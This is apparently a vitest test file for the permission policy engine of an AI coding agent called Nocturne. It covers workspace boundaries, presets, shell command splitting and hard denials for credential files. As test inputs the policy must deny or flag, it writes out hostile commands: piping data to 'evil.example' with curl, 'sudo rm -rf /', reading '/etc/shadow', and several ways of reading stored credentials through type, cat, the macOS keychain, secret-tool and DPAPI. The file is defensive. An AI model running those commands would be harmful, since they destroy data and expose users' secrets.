import { describe, expect, it } from "vitest";

import type { Grant, PermissionSubject } from "../protocol/index.js";
import {
  computeWhere,
  createDefaultPolicy,
  createRulePolicy,
  createWorkspaceReadPolicy,
  isCompositeShell,
  lexShellCommand,
  shellSegments,
  shellTailExecutables,
} from "./index.js";

const WS = "C:\\ws\\proj";
const HOME = "C:\\Users\\tester\\.nocturne";
const SESSIONS = "C:\\Users\\tester\\.nocturne\\sessions";

describe("computeWhere", () => {
  it("等于工作区根 → workspace", () => {
    expect(computeWhere("C:\\ws\\proj", WS, false)).toBe("workspace");
  });

  it("工作区内子路径 → workspace（含反斜杠/正斜杠混用）", () => {
    expect(computeWhere("C:\\ws\\proj\\src\\a.ts", WS, false)).toBe("workspace");
    expect(computeWhere("C:/ws/proj/src/a.ts", WS, false)).toBe("workspace");
  });

  it("工作区外 → outside", () => {
    expect(computeWhere("C:\\ws\\other\\a.ts", WS, false)).toBe("outside");
    expect(computeWhere("D:\\x", WS, false)).toBe("outside");
  });

  it("前缀陷阱：C:\\ws\\proj2 不在 C:\\ws\\proj 内", () => {
    expect(computeWhere("C:\\ws\\proj2\\a.ts", WS, false)).toBe("outside");
  });

  it("大小写不敏感时大小写差异仍算内部", () => {
    expect(computeWhere("c:\\WS\\PROJ\\a.ts", WS, false)).toBe("workspace");
  });

  it("大小写敏感时大小写差异算外部", () => {
    expect(computeWhere("c:\\ws\\proj\\a.ts", WS, true)).toBe("outside");
    expect(computeWhere("C:\\ws\\proj\\a.ts", WS, true)).toBe("workspace");
  });

  it("尾部多余分隔符不影响判定", () => {
    expect(computeWhere("C:\\ws\\proj\\", WS, false)).toBe("workspace");
  });
});

describe("createWorkspaceReadPolicy（Phase 1 固定策略）", () => {
  const policy = createWorkspaceReadPolicy({
    workspaceRoot: WS,
    caseSensitive: false,
  });
  const subject = (over: Partial<PermissionSubject>): PermissionSubject => ({
    kind: "read",
    target: "x",
    ...over,
  });

  it("工作区内 read → allow，where 被填充", () => {
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\proj\\a.ts" })]);
    expect(r.decision.action).toBe("allow");
    expect(r.subjects[0]?.where).toBe("workspace");
  });

  it("工作区外 read → deny", () => {
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\evil.txt" })]);
    expect(r.decision.action).toBe("deny");
    expect(r.decision.source).toBe("rule");
    expect(r.subjects[0]?.where).toBe("outside");
  });

  it("非 read 类别一律 deny（Phase 1 无写/执行工具）", () => {
    const r = policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" })]);
    expect(r.decision.action).toBe("deny");
  });

  it("resolved 缺失 → deny（无法证明在工作区内）", () => {
    const r = policy.evaluate([subject({})]);
    expect(r.decision.action).toBe("deny");
    expect(r.subjects[0]?.where).toBeUndefined();
  });

  it("多主体：任一 deny → 整体 deny", () => {
    const r = policy.evaluate([
      subject({ resolved: "C:\\ws\\proj\\ok.ts" }),
      subject({ resolved: "C:\\ws\\out.ts" }),
    ]);
    expect(r.decision.action).toBe("deny");
  });

  it("多主体全部允许 → allow", () => {
    const r = policy.evaluate([
      subject({ resolved: "C:\\ws\\proj\\a.ts" }),
      subject({ resolved: "C:\\ws\\proj\\b\\c.ts" }),
    ]);
    expect(r.decision.action).toBe("allow");
  });

  it("deny 决定包含可解释原因", () => {
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\out.ts" })]);
    expect(r.decision.reason).toContain("out.ts");
  });
});

describe("createDefaultPolicy（Phase 2 default 预设）", () => {
  const subject = (over: Partial<PermissionSubject>): PermissionSubject => ({
    kind: "read",
    target: "x",
    ...over,
  });

  it("工作区内 read → allow", () => {
    const policy = createDefaultPolicy({ workspaceRoot: WS, caseSensitive: false });
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\proj\\a.ts" })]);
    expect(r.decision.action).toBe("allow");
    expect(r.decision.source).toBe("rule");
  });

  it("空主体集 → allow（工具声明不触碰任何资源）", () => {
    const policy = createDefaultPolicy({ workspaceRoot: WS, caseSensitive: false });
    expect(policy.evaluate([]).decision.action).toBe("allow");
  });

  it("工作区外 read → ask", () => {
    const policy = createDefaultPolicy({ workspaceRoot: WS, caseSensitive: false });
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\other\\a.ts" })]);
    expect(r.decision.action).toBe("ask");
    expect(r.decision.source).toBe("rule");
  });

  it("工作区内 edit / shell → ask", () => {
    const policy = createDefaultPolicy({ workspaceRoot: WS, caseSensitive: false });
    expect(
      policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" })]).decision.action,
    ).toBe("ask");
    expect(policy.evaluate([subject({ kind: "shell", target: "npm test" })]).decision.action).toBe(
      "ask",
    );
  });

  it("混合主体：含非工作区读 → 整体 ask", () => {
    const policy = createDefaultPolicy({ workspaceRoot: WS, caseSensitive: false });
    const r = policy.evaluate([
      subject({ resolved: "C:\\ws\\proj\\a.ts" }),
      subject({ resolved: "C:\\ws\\out\\b.ts" }),
    ]);
    expect(r.decision.action).toBe("ask");
  });

  it("autoApproveAsk：ask 提升为 allow（source 仍为 rule）", () => {
    const policy = createDefaultPolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      autoApproveAsk: true,
    });
    const r = policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" })]);
    expect(r.decision.action).toBe("allow");
    expect(r.decision.source).toBe("rule");
    expect(r.decision.reason).toContain("自动批准");
  });

  it("autoApproveAsk：本就 allow 的工作区读不受影响", () => {
    const policy = createDefaultPolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      autoApproveAsk: true,
    });
    const r = policy.evaluate([subject({ resolved: "C:\\ws\\proj\\a.ts" })]);
    expect(r.decision.action).toBe("allow");
    expect(r.decision.reason).not.toContain("自动批准");
  });
});

describe("createRulePolicy（Phase 3 规则引擎）", () => {
  const subject = (over: Partial<PermissionSubject>): PermissionSubject => ({
    kind: "read",
    target: "x",
    ...over,
  });
  type ExtraOptions = Omit<
    Parameters<typeof createRulePolicy>[0],
    "workspaceRoot" | "caseSensitive" | "preset" | "presetContext"
  >;
  const policyFor = (
    preset: "read-only" | "default" | "auto-edit" | "guarded" | "smart" | "bypass",
    extra?: ExtraOptions,
  ) =>
    createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset,
      presetContext: { sessionsDir: SESSIONS, sessionId: "s1", nocturneHome: HOME },
      ...extra,
    });
  const actionOf = (
    preset: "read-only" | "default" | "auto-edit" | "guarded" | "smart" | "bypass",
    s: PermissionSubject,
    extra?: ExtraOptions,
  ) => policyFor(preset, extra).evaluate([s]).decision.action;

  it("预设矩阵：read-only", () => {
    expect(actionOf("read-only", subject({ resolved: "C:\\ws\\proj\\a.ts" }))).toBe("allow");
    expect(actionOf("read-only", subject({ resolved: "D:\\else\\a.ts" }))).toBe("ask");
    expect(actionOf("read-only", subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" }))).toBe(
      "deny",
    );
    expect(actionOf("read-only", subject({ kind: "shell", target: "ls" }))).toBe("ask");
  });

  it("预设矩阵：auto-edit / guarded", () => {
    expect(actionOf("auto-edit", subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" }))).toBe(
      "allow",
    );
    expect(actionOf("auto-edit", subject({ kind: "edit", resolved: "D:\\else\\a.ts" }))).toBe(
      "ask",
    );
    expect(actionOf("guarded", subject({ kind: "shell", target: "pnpm test" }))).toBe("allow");
    expect(actionOf("guarded", subject({ kind: "edit", resolved: "D:\\else\\a.ts" }))).toBe("ask");
  });

  it("受保护路径：default 中 .git/.nocturne edit → ask", () => {
    const r = policyFor("default").evaluate([
      subject({ kind: "edit", resolved: "C:\\ws\\proj\\.git\\config" }),
    ]);
    expect(r.decision.action).toBe("ask");
    expect(r.decision.matchedRule?.rule?.label).toBe("受保护路径");
    expect(
      actionOf("default", subject({ kind: "edit", resolved: "C:\\ws\\proj\\.nocturne\\x.json" })),
    ).toBe("ask");
  });

  it("read-only 中受保护路径保持 deny（不生成 ask 规则）", () => {
    const r = policyFor("read-only").evaluate([
      subject({ kind: "edit", resolved: "C:\\ws\\proj\\.git\\config" }),
    ]);
    expect(r.decision.action).toBe("deny");
    expect(r.decision.matchedRule?.rule?.label).not.toBe("受保护路径");
  });

  it("授权数据保护：config.json / trust.json / grants/** 的 edit → ask 且带标签", () => {
    for (const p of [`${HOME}\\config.json`, `${HOME}\\trust.json`, `${HOME}\\grants\\abc.json`]) {
      const r = policyFor("guarded").evaluate([subject({ kind: "edit", resolved: p })]);
      expect(r.decision.action).toBe("ask");
      expect(r.decision.matchedRule?.rule?.label).toBe("修改 Nocturne 授权配置");
    }
    // read-only 中仍是 deny
    expect(actionOf("read-only", subject({ kind: "edit", resolved: `${HOME}\\trust.json` }))).toBe(
      "deny",
    );
  });

  it("本会话落盘目录 read → allow；其他会话附件仍 ask", () => {
    expect(
      actionOf("default", subject({ resolved: `${SESSIONS}\\attachments\\s1\\call1.txt` })),
    ).toBe("allow");
    const r = policyFor("default").evaluate([
      subject({ resolved: `${SESSIONS}\\attachments\\s2\\call1.txt` }),
    ]);
    expect(r.decision.action).toBe("ask");
    expect(r.decision.matchedRule?.rule?.label).not.toBe("本会话落盘目录");
  });

  it("同项目面板放行只匹配解析后的版本文件路径", () => {
    const pageFile = `${SESSIONS}\\attachments\\s2\\page.html`;
    const policy = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      presetContext: { sessionsDir: SESSIONS, sessionId: "s1", projectPageFiles: [pageFile] },
    });
    const action = (resolved: string | undefined) =>
      policy.evaluate([subject({ target: pageFile, ...(resolved ? { resolved } : {}) })]).decision
        .action;
    expect(action(pageFile)).toBe("allow");
    expect(action(`${SESSIONS}\\attachments\\s3\\other.html`)).toBe("ask");
    expect(action(undefined)).toBe("ask");
  });

  it("guarded 高风险 shell 保持 ask", () => {
    const r = policyFor("guarded").evaluate([subject({ kind: "shell", target: "sudo rm -rf /" })]);
    expect(r.decision.action).toBe("ask");
    // ADR-0022 第 1 节后：不再是预设规则命中，而是宽 allow 被高风险元数据降级
    expect(r.decision.matchedRule?.description).toBe("预设 guarded 高风险命令");
  });

  it("guarded 多行命令命中 * 后逐段求值，不落到默认询问", () => {
    const multi = policyFor("guarded").evaluate([
      subject({ kind: "shell", target: 'git status --short\nWrite-Output "---"\ngit log -5' }),
    ]);
    expect(multi.decision.action).toBe("allow");
    const risky = policyFor("guarded").evaluate([
      subject({ kind: "shell", target: "git status\nsudo rm -rf /" }),
    ]);
    expect(risky.decision.action).toBe("ask");
    expect(risky.decision.matchedRule?.origin).not.toBe("default");
  });

  it("分层规则后写优先：用户规则覆盖预设", () => {
    const policy = policyFor("default", {
      rules: [
        {
          rule: { kind: "edit", pattern: "src/**", action: "allow" },
          origin: "user",
        },
      ],
    });
    const r = policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\src\\a.ts" })]);
    expect(r.decision.action).toBe("allow");
    expect(r.decision.matchedRule?.origin).toBe("user");
  });

  it("不可信项目规则只收紧：deny 生效，allow 不放宽", () => {
    const policy = policyFor("default", {
      untrustedRules: [
        // 试图收紧：edit src/** deny
        { rule: { kind: "edit", pattern: "src/**", action: "deny" }, origin: "project-untrusted" },
        // 试图放宽（构造中不应出现 allow，但防御性验证）：shell * allow
        { rule: { kind: "shell", pattern: "*", action: "allow" }, origin: "project-untrusted" },
      ],
    });
    expect(
      policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\src\\a.ts" })]).decision
        .action,
    ).toBe("deny");
    // 不可信 allow 不会把 ask 提升为 allow
    expect(policy.evaluate([subject({ kind: "shell", target: "ls" })]).decision.action).toBe("ask");
  });

  it("组合命令：窄模式的 allow 降级为 ask", () => {
    const rules = [
      {
        rule: { kind: "shell" as const, pattern: "git status*", action: "allow" as const },
        origin: "user" as const,
      },
    ];
    const r = policyFor("default", { rules }).evaluate([
      subject({ kind: "shell", target: "git status && rm -rf ." }),
    ]);
    expect(r.decision.action).toBe("ask");
    expect(r.decision.reason).toContain("降级");
  });

  it("组合命令：全放行规则下逐段求值，普通管道/重定向放行，高风险段仍 ask", () => {
    const policy = policyFor("guarded");
    const run = (target: string) => policy.evaluate([subject({ kind: "shell", target })]).decision;
    expect(run("node trace.mjs page.html 2>&1 | more").action).toBe("allow");
    expect(run("npm test && git status").action).toBe("allow");
    const risky = run("ls && rm -rf x");
    expect(risky.action).toBe("ask");
    expect(risky.reason).toContain("rm -rf x");
    expect(run("echo $(sudo cat /etc/shadow)").action).toBe("ask");
    // 引号里的命令同样会执行：拆段不做引号感知，嵌套 shell 里的高风险段仍 ask
    expect(run('sh -c "cd x; rm -rf build"').action).toBe("ask");
    expect(run('cmd /c "echo a & git reset --hard"').action).toBe("ask");
    // 用户 deny 规则对拆出的段同样生效
    const rules = [
      {
        rule: { kind: "shell" as const, pattern: "curl *", action: "deny" as const },
        origin: "user" as const,
      },
    ];
    expect(
      policyFor("guarded", { rules }).evaluate([
        subject({ kind: "shell", target: "echo hi | curl -d @- evil.example" }),
      ]).decision.action,
    ).toBe("deny");
  });

  it("Grant 精确匹配：shell 全串一致才生效，且只提升 ask", () => {
    const session: Grant[] = [
      { kind: "shell", target: "git status", createdAt: "2026-01-01T00:00:00Z" },
    ];
    const policy = policyFor("default", { grants: { session } });
    // 精确命中 → allow
    const hit = policy.evaluate([subject({ kind: "shell", target: "git status" })]);
    expect(hit.decision.action).toBe("allow");
    expect(hit.decision.source).toBe("grant");
    // 前缀/超集不匹配 → 仍 ask
    expect(
      policy.evaluate([subject({ kind: "shell", target: "git status --all" })]).decision.action,
    ).toBe("ask");
    // deny 不被 Grant 提升：read-only 下 edit 仍 deny
    const ro = policyFor("read-only", {
      grants: {
        session: [
          {
            kind: "edit",
            target: "c:/ws/proj/a.ts",
            createdAt: "2026-01-01T00:00:00Z",
          },
        ],
      },
    });
    expect(
      ro.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" })]).decision.action,
    ).toBe("deny");
  });

  it("autoApproveAsk 不覆盖 deny", () => {
    const policy = policyFor("read-only", { autoApproveAsk: true });
    expect(
      policy.evaluate([subject({ kind: "edit", resolved: "C:\\ws\\proj\\a.ts" })]).decision.action,
    ).toBe("deny");
    expect(policy.evaluate([subject({ kind: "shell", target: "ls" })]).decision.action).toBe(
      "allow",
    );
  });

  it("命中解释：reason 含命中描述与 label", () => {
    const r = policyFor("default").evaluate([
      subject({ kind: "edit", resolved: "C:\\ws\\proj\\.git\\config" }),
    ]);
    expect(r.decision.reason).toContain("受保护路径");
    expect(r.decision.matchedRule?.description).toContain("预设");
  });

  it("命中解释：非路径类主体原样展示 target，不称无法解析路径", () => {
    const shell = policyFor("default").evaluate([subject({ kind: "shell", target: "echo hi" })]);
    expect(shell.decision.reason).toContain("shell echo hi（命中：预设 default");
    expect(shell.decision.reason).not.toContain("无法解析路径");

    // 路径类主体没解析出 resolved 时仍如实说明
    const read = policyFor("default").evaluate([subject({ kind: "read", target: "C:\\gone\\x" })]);
    expect(read.decision.reason).toContain("无法解析路径");
  });
});

describe("shell 轻量词法切分（permissions.md 5.3 / tools.md 第 6 节）", () => {
  it("shellSegments：控制符切分，空段忽略", () => {
    expect(shellSegments("a && b")).toEqual(["a", "b"]);
    expect(shellSegments("a || b ; c")).toEqual(["a", "b", "c"]);
    // 2>&1 的 &1 仍是独立短段（沿用旧实现语义；重定向符不拆开前面的词）
    expect(shellSegments("node t.js 2>&1 | more")).toEqual(["node t.js 2>", "1", "more"]);
    // 连续分隔符不产生空段
    expect(shellSegments("a ; ; b")).toEqual(["a", "b"]);
    expect(shellSegments("")).toEqual([]);
  });

  it("shellSegments：不做引号感知，引号内的控制符照样切分（保守）", () => {
    expect(shellSegments('echo "a;b" && c')).toEqual(['echo "a', 'b"', "c"]);
    expect(shellSegments('sh -c "cd x; rm -rf build"')).toEqual(['sh -c "cd x', 'rm -rf build"']);
    // Windows 路径反斜杠原样保留
    expect(shellSegments("type C:\\x\\y.txt | sort")).toEqual(["type C:\\x\\y.txt", "sort"]);
  });

  it("lexShellCommand：引号内的控制符不切分，\\| 转义不切断", () => {
    expect(lexShellCommand('echo "a;b"').map((t) => t.separator)).toEqual([false]);
    expect(lexShellCommand("echo a\\|b").map((t) => t.separator)).toEqual([false]);
  });

  it("lexShellCommand：保留分隔符并区分 | 与 ||", () => {
    const texts = lexShellCommand("a | b || c").map((t) => t.text);
    expect(texts).toEqual(["a ", "|", " b ", "||", " c"]);
    const sepKinds = lexShellCommand('echo "a|b"').map((t) => t.separator);
    expect(sepKinds).toEqual([false]);
  });

  it("shellTailExecutables：只报告各独立命令的管道末段", () => {
    expect(shellTailExecutables("a | more && b | less")).toEqual(["more", "less"]);
    expect(shellTailExecutables("a | more | sort")).toEqual(["sort"]);
    expect(shellTailExecutables('echo "a | more"')).toEqual(["echo"]);
    expect(shellTailExecutables("a | more")).toEqual(["more"]);
    // 带路径与引号的可执行名取 basename
    expect(shellTailExecutables('dir | "C:\\Windows\\System32\\more.com" /p')).toEqual([
      "more.com",
    ]);
    // 空段不产生条目
    expect(shellTailExecutables("a && && b | less")).toEqual(["a", "less"]);
  });

  it("isCompositeShell 保持保守：引号内控制符仍判组合", () => {
    expect(isCompositeShell('echo "a;b"')).toBe(true);
    expect(isCompositeShell("echo hi")).toBe(false);
  });
});

describe("shell 方言分段（ADR-0022 第 6 节）", () => {
  it("PowerShell 方言另切脚本块 { }；POSIX 方言不切", () => {
    const cmd = "1..3 | ForEach-Object { rm $_ -r -f }";
    expect(shellSegments(cmd, "powershell")).toEqual(["1..3", "ForEach-Object", "rm $_ -r -f"]);
    const posix = shellSegments(cmd, "posix");
    expect(posix.some((s) => s === "rm $_ -r -f")).toBe(false);
    // isCompositeShell 同样按方言判定
    expect(isCompositeShell("{ echo hi }", "powershell")).toBe(true);
    expect(isCompositeShell("{ echo hi }", "posix")).toBe(false);
    // 未携带 shell 种类时按 POSIX 保守处理
    expect(shellSegments(cmd)).toEqual(posix);
  });

  it("PowerShell 方言仍切 ; | && || $( 与调用运算符 &", () => {
    expect(shellSegments("a; b | c && d", "powershell")).toEqual(["a", "b", "c", "d"]);
    expect(shellSegments("& 'x.ps1' ; y", "powershell")).toEqual(["'x.ps1'", "y"]);
    expect(shellSegments("echo $(pwd)", "powershell")).toEqual(["echo", "pwd"]);
  });
});

describe("provider-setup 权限规则（provider-setup.md 第 4 节）", () => {
  const subject = (over: Partial<PermissionSubject>): PermissionSubject => ({
    kind: "read",
    target: "x",
    ...over,
  });
  const CRED_INDEX = `${HOME}\\credentials.json`;
  const protectedPaths = {
    lexical: [CRED_INDEX],
    resolved: [`C:\\Users\\tester\\.nocturne\\credentials.json`],
  };

  it("providers.json 加入授权数据组：edit → ask 且带标签", () => {
    const policy = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "guarded",
      presetContext: { nocturneHome: HOME },
    });
    const r = policy.evaluate([subject({ kind: "edit", resolved: `${HOME}\\providers.json` })]);
    expect(r.decision.action).toBe("ask");
    expect(r.decision.matchedRule?.rule?.label).toBe("修改 Nocturne 授权配置");
  });

  it.each(["read-only", "default", "auto-edit", "guarded", "smart", "bypass"] as const)(
    "%s：直接改 schedules.json 至少 ask（不走 schedule 主体时也不能静默写入）",
    (preset) => {
      const policy = createRulePolicy({
        workspaceRoot: WS,
        caseSensitive: false,
        preset,
        presetContext: { nocturneHome: HOME },
      });
      const result = policy.evaluate([
        subject({ kind: "edit", resolved: `${HOME}\\schedules.json` }),
      ]);
      expect(result.decision.action).toBe(preset === "read-only" ? "deny" : "ask");
      if (preset !== "read-only") {
        expect(result.decision.matchedRule?.rule?.label).toBe("修改定时任务");
        expect(result.userOnly).toBe(true);
      }
    },
  );

  it.each(["read-only", "default", "auto-edit", "guarded", "smart", "bypass"] as const)(
    "%s：external-agents.json 加入授权数据组，edit 至少 ask",
    (preset) => {
      const policy = createRulePolicy({
        workspaceRoot: WS,
        caseSensitive: false,
        preset,
        presetContext: { nocturneHome: HOME },
      });
      const result = policy.evaluate([
        subject({ kind: "edit", resolved: `${HOME}\\external-agents.json` }),
      ]);
      expect(result.decision.action).toBe(preset === "read-only" ? "deny" : "ask");
      if (preset !== "read-only")
        expect(result.decision.matchedRule?.rule?.label).toBe("修改 Nocturne 授权配置");
    },
  );

  it.each(["read-only", "default", "auto-edit", "guarded", "smart", "bypass"] as const)(
    "%s：acp-adapters（受管适配器可执行代码）加入授权数据组，edit 至少 ask",
    (preset) => {
      const policy = createRulePolicy({
        workspaceRoot: WS,
        caseSensitive: false,
        preset,
        presetContext: { nocturneHome: HOME },
      });
      const result = policy.evaluate([
        subject({
          kind: "edit",
          resolved: `${HOME}\\acp-adapters\\claude-code\\0.113.0\\node_modules\\x\\dist\\index.js`,
        }),
      ]);
      expect(result.decision.action).toBe(preset === "read-only" ? "deny" : "ask");
      if (preset !== "read-only")
        expect(result.decision.matchedRule?.rule?.label).toBe("修改 Nocturne 授权配置");
    },
  );

  it("凭据索引内置硬拒绝：任何规则/Grant/--yes/guarded 都不能放开", () => {
    const grants: Grant[] = [
      { kind: "read", target: CRED_INDEX, createdAt: "2026-01-01T00:00:00Z" },
    ];
    for (const preset of ["read-only", "default", "auto-edit", "guarded"] as const) {
      for (const extra of [
        { protectedPaths },
        // Grant 精确匹配也不能放开
        { protectedPaths, grants: { session: grants } },
        // --yes 也不能放开
        { protectedPaths, autoApproveAsk: true },
        // 用户层显式 allow 也不能放开
        {
          protectedPaths,
          rules: [{ rule: { pattern: "**", action: "allow" as const }, origin: "user" as const }],
        },
      ]) {
        const policy = createRulePolicy({
          workspaceRoot: WS,
          caseSensitive: false,
          preset,
          ...extra,
        });
        for (const kind of ["read", "edit"] as const) {
          const r = policy.evaluate([subject({ kind, target: CRED_INDEX, resolved: CRED_INDEX })]);
          expect(r.decision.action).toBe("deny");
          expect(r.decision.reason).toContain("硬拒绝");
          // 标签与 permissions.md 5.3 对齐
          expect(r.decision.reason).toContain("Nocturne 凭据文件");
        }
      }
    }
  });

  it("硬拒绝同时匹配词法路径与真实路径（junction 不能绕过）", () => {
    const policy = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "guarded",
      protectedPaths,
    });
    // 词法不同、真实路径命中
    const viaJunction = policy.evaluate([
      subject({
        kind: "read",
        target: "D:\\junction\\credentials.json",
        resolved: CRED_INDEX,
      }),
    ]);
    expect(viaJunction.decision.action).toBe("deny");
    // 原子写临时文件同样拒绝
    const tmp = policy.evaluate([subject({ kind: "edit", target: `${CRED_INDEX}.tmp-1234` })]);
    expect(tmp.decision.action).toBe("deny");
  });

  it("凭据相关命令至少 ask：shell allow 命中时降级并带标签", () => {
    const policy = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "guarded",
      protectedPaths,
    });
    for (const cmd of [
      `type ${CRED_INDEX}`,
      "security find-generic-password -s nocturne -a corp -w",
      "secret-tool lookup service nocturne provider corp",
      'powershell -NoProfile -Command "[System.Security.Cryptography.ProtectedData]::Unprotect()"',
    ]) {
      const r = policy.evaluate([subject({ kind: "shell", target: cmd, shellCwd: WS })]);
      expect(r.decision.action).toBe("ask");
      expect(r.decision.reason).toContain("可能读取 Nocturne 凭据");
    }
    // 普通命令不受影响
    expect(
      policy.evaluate([subject({ kind: "shell", target: "git status", shellCwd: WS })]).decision
        .action,
    ).toBe("allow");
  });

  it("凭据命令按路径判断：真实凭据路径与位置不确定写法在 guarded 与 bypass 下均为 ask 且 userOnly", () => {
    const externalCredentialPaths = {
      lexical: ["C:/ext/magpie.json"],
      resolved: ["C:/ext/magpie.json"],
    };
    const extPolicy = (preset: "guarded" | "bypass") =>
      createRulePolicy({
        workspaceRoot: WS,
        caseSensitive: false,
        preset,
        protectedPaths,
        externalCredentialPaths,
      });

    const cases: { cmd: string; shellCwd?: string | undefined }[] = [
      // 绝对路径大小写、分隔符变体、引号包裹与 POSIX 盘符写法
      { cmd: "type C:/USERS/TESTER/.NOCTURNE/CREDENTIALS.JSON", shellCwd: WS },
      { cmd: `type "${CRED_INDEX}"`, shellCwd: WS },
      { cmd: `type '${CRED_INDEX.replaceAll("\\", "/")}'`, shellCwd: WS },
      { cmd: "cat /c/Users/tester/.nocturne/credentials.json", shellCwd: WS },
      { cmd: "cat /mnt/c/Users/tester/.nocturne/credentials.json", shellCwd: WS },
      { cmd: "cat /cygdrive/c/Users/tester/.nocturne/credentials.json", shellCwd: WS },
      // ~、环境变量与变量引用
      { cmd: "type ~/.nocturne/credentials.json", shellCwd: WS },
      { cmd: "Get-Content $env:USERPROFILE\\.nocturne\\credentials.json", shellCwd: WS },
      { cmd: 'cat "$HOME/.nocturne/credentials.json"', shellCwd: WS },
      { cmd: "type %USERPROFILE%\\.nocturne\\credentials.json", shellCwd: WS },
      // 切换目录
      { cmd: "cd C:/home; cat credentials.json", shellCwd: WS },
      { cmd: "Set-Location C:/home; gc .\\credentials.json", shellCwd: WS },
      // shellCwd 位于凭据目录或缺失
      { cmd: "cat credentials.json", shellCwd: HOME },
      { cmd: "cat credentials.json", shellCwd: undefined },
      // 外部凭据绝对路径与所在目录 shellCwd
      { cmd: "type C:/ext/magpie.json", shellCwd: WS },
      { cmd: "type magpie.json", shellCwd: "C:/ext" },
      // 8.3 短名
      { cmd: "type C:\\Users\\TESTER~1\\.nocturne\\credentials.json", shellCwd: WS },
      // 真实日志派生写法（使用假路径）
      {
        cmd: 'node -e \'const x=JSON.parse(fs.readFileSync("C:/ext/magpie.json","utf8"))\'',
        shellCwd: WS,
      },
      {
        cmd: "foreach ($name in @('config.json', 'magpie.json')) { $src = Join-Path C:\\home $name; Copy-Item $src Z:\\x }",
        shellCwd: WS,
      },
      {
        cmd: 'node -e \'fs.readFileSync(path.join(os.homedir(), ".nocturne", "credentials.json"))\'',
        shellCwd: WS,
      },
      { cmd: "writeJson(`${home}/magpie.json`, {})", shellCwd: WS },
      // 三条系统凭据后端命令
      { cmd: "security find-generic-password -s nocturne -a corp -w", shellCwd: WS },
      { cmd: "secret-tool lookup service nocturne provider corp", shellCwd: WS },
      {
        cmd: 'powershell -NoProfile -Command "[System.Security.Cryptography.ProtectedData]::Unprotect()"',
        shellCwd: WS,
      },
    ];

    for (const preset of ["guarded", "bypass"] as const) {
      const policy = extPolicy(preset);
      for (const { cmd, shellCwd } of cases) {
        const r = policy.evaluate([subject({ kind: "shell", target: cmd, shellCwd })]);
        expect(r.decision.action, `${preset}: ${cmd}`).toBe("ask");
        expect(r.decision.reason, `${preset}: ${cmd}`).toContain("可能读取 Nocturne 凭据");
        expect(r.userOnly, `${preset}: ${cmd}`).toBe(true);
      }
    }

    // Grant 与 --yes 在 ask 层的批准行为不变
    const askCmd = "type ~/.nocturne/credentials.json";
    const withGrant = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "bypass",
      protectedPaths,
      grants: {
        session: [{ kind: "shell", target: askCmd, createdAt: "2026-01-01T00:00:00Z" }],
      },
    });
    expect(
      withGrant.evaluate([subject({ kind: "shell", target: askCmd, shellCwd: WS })]).decision
        .action,
    ).toBe("allow");

    const withYes = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "bypass",
      protectedPaths,
      autoApproveAsk: true,
    });
    expect(
      withYes.evaluate([subject({ kind: "shell", target: askCmd, shellCwd: WS })]).decision.action,
    ).toBe("allow");
  });

  it("非真实凭据绝对路径与静态可确定搜索命令不再触发凭据提示", () => {
    const externalCredentialPaths = {
      lexical: ["C:/ext/magpie.json"],
      resolved: ["C:/ext/magpie.json"],
    };
    const bypass = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "bypass",
      protectedPaths,
      externalCredentialPaths,
    });
    const guarded = createRulePolicy({
      workspaceRoot: WS,
      caseSensitive: false,
      preset: "guarded",
      protectedPaths,
      externalCredentialPaths,
    });

    const commands = [
      "$c = Get-Content -Raw Z:\\mockups\\impl\\r1\\home\\credentials.json | ConvertFrom-Json; $c.PSObject.Properties.Name",
      [
        '$ErrorActionPreference = "Stop"',
        'Remove-Item -Recurse -Force -ErrorAction SilentlyContinue "Z:\\wt\\r1\\.tmp-e2e\\home\\remote.json","Z:\\wt\\r1\\.tmp-e2e\\home\\credentials.json"',
      ].join("\n"),
      'rg -n "credentials.json" packages -g "*.ts" -g "!**/test/**" | Select-Object -First 5',
      "rg -n '来源标记|状态栏|magpie.json' docs/apps/desktop.md; rg -n 'magpie.json' docs/architecture/config.md",
      'rg -n "magpie.json" next-app',
      'rg -n "credentials.json" .nocturne-bak',
      "cat /c/tmp/home/credentials.json",
      "git status",
    ];

    for (const cmd of commands) {
      const br = bypass.evaluate([subject({ kind: "shell", target: cmd, shellCwd: WS })]);
      expect(br.decision.action, `bypass: ${cmd}`).toBe("allow");
      expect(br.userOnly, `bypass userOnly: ${cmd}`).not.toBe(true);

      const gr = guarded.evaluate([subject({ kind: "shell", target: cmd, shellCwd: WS })]);
      expect(gr.decision.reason, `guarded: ${cmd}`).not.toContain("可能读取 Nocturne 凭据");
    }
  });

  it("caseSensitive 为 true 时不转换 POSIX 盘符路径", () => {
    const policy = createRulePolicy({
      workspaceRoot: "/ws/proj",
      caseSensitive: true,
      preset: "bypass",
      protectedPaths: {
        lexical: ["c:/Users/tester/.nocturne/credentials.json"],
        resolved: ["c:/Users/tester/.nocturne/credentials.json"],
      },
    });
    const result = policy.evaluate([
      subject({
        kind: "shell",
        target: "cat /c/Users/tester/.nocturne/credentials.json",
        shellCwd: "/ws/proj",
      }),
    ]);
    expect(result.decision.action).toBe("allow");
    expect(result.userOnly).not.toBe(true);
  });
});
